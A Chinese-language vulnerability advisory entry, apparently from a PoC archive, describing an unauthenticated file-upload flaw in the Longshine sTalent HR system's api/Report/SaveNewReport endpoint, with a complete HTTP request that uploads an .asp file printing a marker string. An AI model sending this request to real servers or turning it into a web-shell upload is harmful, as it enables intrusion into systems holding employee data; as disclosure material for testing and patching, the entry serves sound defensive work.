---
title: 朗新sTalent api/Report/SaveNewReport 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 朗新sTalent
published: '2025-12-05'
poc: Public
language: http
source: https://gobysec.net/updates#Longshine
biupoc_url: https://poc.biu.life/ti/OE3W2ImMtIM6R_PfBGPDL7nJqxfhQp33Ff11WRvvNsoPo8hEkeQ3iwoSBAkabXBGXXyCatEbQ0Jzdc81ZWqR8AnhjzUmWnODJjgFvngK4Q
references:
- https://www.gm7.org/archives/15634
---

# 朗新sTalent api/Report/SaveNewReport 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OE3W2ImMtIM6R_PfBGPDL7nJqxfhQp33Ff11WRvvNsoPo8hEkeQ3iwoSBAkabXBGXXyCatEbQ0Jzdc81ZWqR8AnhjzUmWnODJjgFvngK4Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：朗新sTalent
- **收录日期**：2025-12-05
- **PoC 状态**：Public

## 描述

北京朗新天霁软件技术有限公司开发的朗新sTalent系统是一款专注于解决跨地域、多层次集团发展过程中人力资源管控、协调性及资源共享问题的系统。该系统的 api/Report/SaveNewReport 接口存在文件上传漏洞，攻击者可通过上传恶意文件实现命令执行，从而获取敏感信息并对系统造成严重威胁。

## PoC

```http
POST /api/Report/SaveNewReport?rptId=2 HTTP/1.1
Host:
Content-Type: multipart/form-data; boundary=7e14e267b081de44454417c892579161b33a66cefc9023d14918e3be82cf

--7e14e267b081de44454417c892579161b33a66cefc9023d14918e3be82cf
Content-Disposition: form-data; name="file"; filename="8Eb583cB.asp"
Content-Type: application/octet-stream

<%Response.Write("A735FBD4")%>
--7e14e267b081de44454417c892579161b33a66cefc9023d14918e3be82cf--
```

独立文件：[`pocs/2025/2025_朗新stalent-api-report-savenewreport-文件上传漏洞.http`](../../pocs/2025/2025_朗新stalent-api-report-savenewreport-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Longshine
- https://www.gm7.org/archives/15634
